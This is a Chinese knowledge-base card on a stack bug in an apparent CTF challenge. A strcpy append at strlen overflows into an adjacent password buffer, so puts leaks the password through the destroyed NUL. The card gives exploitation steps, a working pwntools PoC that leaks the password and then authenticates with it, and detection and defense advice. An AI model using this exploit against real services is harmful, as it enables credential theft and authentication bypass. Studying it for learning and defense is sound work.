---
id: binary-pwn-stack-strcpy-append-at-strlen-adjacent-secret-puts-leak
title: strcpy 在输入串 strlen 处追加提示语越界写入相邻密码缓冲区，puts 越过被破坏的 NUL 泄露栈上密码
type: scenario
domain: binary
path: binary/pwn/stack
technique: strcpy-append-at-strlen-adjacent-secret-puts-leak
tags:
- pwn
- stack
- strcpy
- strlen
- off-by-one
- info-leak
- puts
- adjacent-buffer
- password
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1130
  verified_at: '2026-12-13T07:51:59+08:00'
  notes: 已对照原文及43张图逐张核对；v4[256]与s[64]相邻布局、fgets读满255字节使strlen顶到边界、strcpy在strlen处追加提示语越界写、fgets密码覆盖提示语NUL、puts越过v4泄露栈上密码与图36-38及原文exp一致，文件名password.txt与图一致；未复跑环境
url: /docs/binary/pwn/stack/binary-pwn-stack-strcpy-append-at-strlen-adjacent-secret-puts-leak/
draft: false
kb_aliases:
- strlen 处 strcpy 追加越界
- 提示语覆写相邻缓冲区
- puts 泄露栈上密码
- 破坏字符串终止符泄露
- 用户名追加 Welcome 提示泄露
---

## 一句话结论

程序把用户读入 `char v4[256]` 后执行 `strcpy(&v4[strlen(v4)], ",\nInput your Password:")` 追加提示语，但没有为追加内容预留空间；当用户名被读满 255 字节（`strlen==255`）时，提示语从最后一个字节开始写穿到紧邻的密码缓冲区 `s[64]`，覆盖了 v4 原本的 NUL。之后 `fgets(s,64)` 读入密码又把提示语的 NUL 覆盖掉，`puts(v4)` 就会越过 v4 边界把密码作为字符串打印出来；拿泄露的密码重连、在密码校验处回填即可通过认证拿后续功能。

## 原理

- **栈布局首尾相接**：`char v4[256]` 位于 `rbp-0x190`，`char s[64]` 位于 `rbp-0x90`——`s` 正好从 `v4` 末尾开始，`v4[256]` 即 `s[0]`。
- **读满让 strlen 顶到边界**：`fgets(v4, 256, stdin)` 最多读 255 字节并写 NUL 到 `v4[255]`。输入 256 个非换行字节时，`v4` 中无换行，`strchr(v4,'\n')` 返回 NULL 不做截断，`strlen(v4)==255`。
- **追加越界**：`strcpy(&v4[255], ",\nInput your Password:")` 从 v4 的最后一个字节开始写入 22 字节提示语及其 NUL（`v4[255..277]`），其中 `v4[256..276]` 落在相邻的 `s` 里；v4 原来的终止符 `v4[255]` 被替换成 `','`。
- **密码填充抹掉新的 NUL**：随后 `fgets(s, 64, stream)` 把 `password.txt` 的密码（本例 23 字节 + 换行 + NUL）读入 `s`，长度超过 21 字节时会覆盖提示语写在 `s` 内（`v4[277]` 附近）的那个 NUL。
- **puts 越界输出**：`puts(v4)` 从 v4 起始一直扫到第一个 NUL；此时 v4 内已无终止符，输出会继续跨过 `v4[255]` 的 `','` 进入 `s`，把密码连同换行一起打印——密码被 Leak。
- **二次连接利用**：密码在第二次连接中作为密码输入回填，`strcmp(s1, s)` 通过后进入发 flag 的分支。整个链不需要覆盖返回地址或绕过保护，是“字符串追加越界 + 终止符破坏”的纯信息泄露利用。

## 触发条件

- 栈上存在“用户名字符串 紧邻 敏感字符串（密码/密钥/canary 副本等）”的布局。
- 某处用 `strcpy(&buf[strlen(buf)], ...)`/`strcat(buf, ...)` 之类方式在字符串末尾追加内容，且没有先校验剩余容量。
- 攻击者能把用户名读满到缓冲区上限且不含换行（`fgets` 读满、或 `read` 不补 NUL 后 `strlen` 顶到边界），使追加起点落在缓冲区最后一个字节。
- 敏感缓冲区在追加之后才被写入（这样它的内容会覆盖提示语的 NUL），且其长度足以越过提示语 NUL 的位置。
- 程序随后把该字符串用 `puts`/`printf("%s")` 等输出给攻击者。

## 利用步骤

1. 反编译确认布局：`v4` 与密码缓冲区 `s` 相邻、`strcpy(&v4[strlen(v4)], ...)` 无容量校验、之后有 `puts(v4)`。
2. 第一次连接：给用户名发送恰好一个缓冲区长度的非换行字节（如 `0x100` 个 `A`），使 `fgets` 读满 255 字节、`strlen=255`、无换行截断。
3. 接收输出：`recvuntil("A,")` 定位到 255 个 `A` 之后的追加逗号，再 `recvuntil('\n')` 读到的就是被 `puts` 带出的密码。
4. 第二次连接：用户名正常输入（如 `abc`），在密码输入处回填泄露的密码，通过 `strcmp` 校验。
5. 进入只对密码持有者开放的后续功能（发 flag / 管理操作）。

## PoC

```python
from pwn import *

HOST, PORT = "target", 9998

# 第一次连接：读满用户名缓冲区，让追加提示语越界，puts 带出密码
io = remote(HOST, PORT)
io.recvuntil(b"Please Input Your Username:")
io.send(b"A" * 0x100)          # 256 字节、无换行：fgets 读 255 字节，strlen=255
io.recvuntil(b"A,")            # 跳过填充与追加的逗号
password = io.recvuntil(b"\n", drop=True)
print("leaked password:", password)
io.close()

# 第二次连接：回填泄露的密码通过校验
io = remote(HOST, PORT)
io.sendline(b"abc")
io.recvuntil(b"Input your Password:")
io.sendline(password)
io.interactive()
```

关键代码形态：

```c
char v4[256];                    // rbp-0x190
char s[64];                      // rbp-0x90，紧邻 v4
fgets(v4, 256, stdin);           // 读满 255 字节时 v4[255]=0
if (strchr(v4, '\n')) *_ = 0;
strcpy(&v4[strlen(v4)], ",\nInput your Password:");  // strlen=255 时从 v4[255] 越界写
stream = fopen("./password.txt", "r");
fgets(s, 64, stream);            // 密码覆盖提示语写入 s 的 NUL
printf("Welcome,");
puts(v4);                        // 越过 v4 边界输出 s 中的密码
```

## 变体与关联

- **同类越界写**：`strcat`/`sprintf`/手写 `while(*p) *p++=...` 在字符串末尾追加时同样可能写穿到相邻栈变量；把追加内容换成固定的 NUL 或短串可制造不同泄露效果。
- **与 canary 泄露的关系**：[[binary-pwn-stack-canary-lowbyte-nul-overwrite-string-leak]] 用溢出改写 canary 低字节的 NUL 让 puts 带出 canary；本卡不靠溢出，而是“追加越界覆盖输入串 NUL + 相邻缓冲区写入”制造无终止符字符串，属于另一类终止符破坏。
- **前提差异**：若密码长度不足以覆盖提示语的 NUL、或两个缓冲区之间有对齐空洞，泄露会在中途终止；可换用不同的填充长度或触发方式。
- **边界**：输出改用 `printf("%s")` 同样受影响；改用长度受控的输出（`write`/`fwrite` 固定长度）或 `strncat` 追加则本链失效。

## 检测与防御

- 检测：代码审计搜索 `strcpy(&x[strlen(x)], ...)`、`strcat(` 与相邻的敏感缓冲区；运行态关注 `puts` 输出中出现非预期长字符串（超过输入长度）。
- 防御：追加前检查剩余容量并用 `strncat`/`snprintf` 精确截断；不要在密码/密钥缓冲区之前放置用户可控字符串；输出用户字符串用固定长度或转义接口。
- 加固：编译期启用 `-D_FORTIFY_SOURCE=2`（可拦截已知目标的 strcpy 溢出）；敏感数据用后立即清零，避免长期驻留栈上。
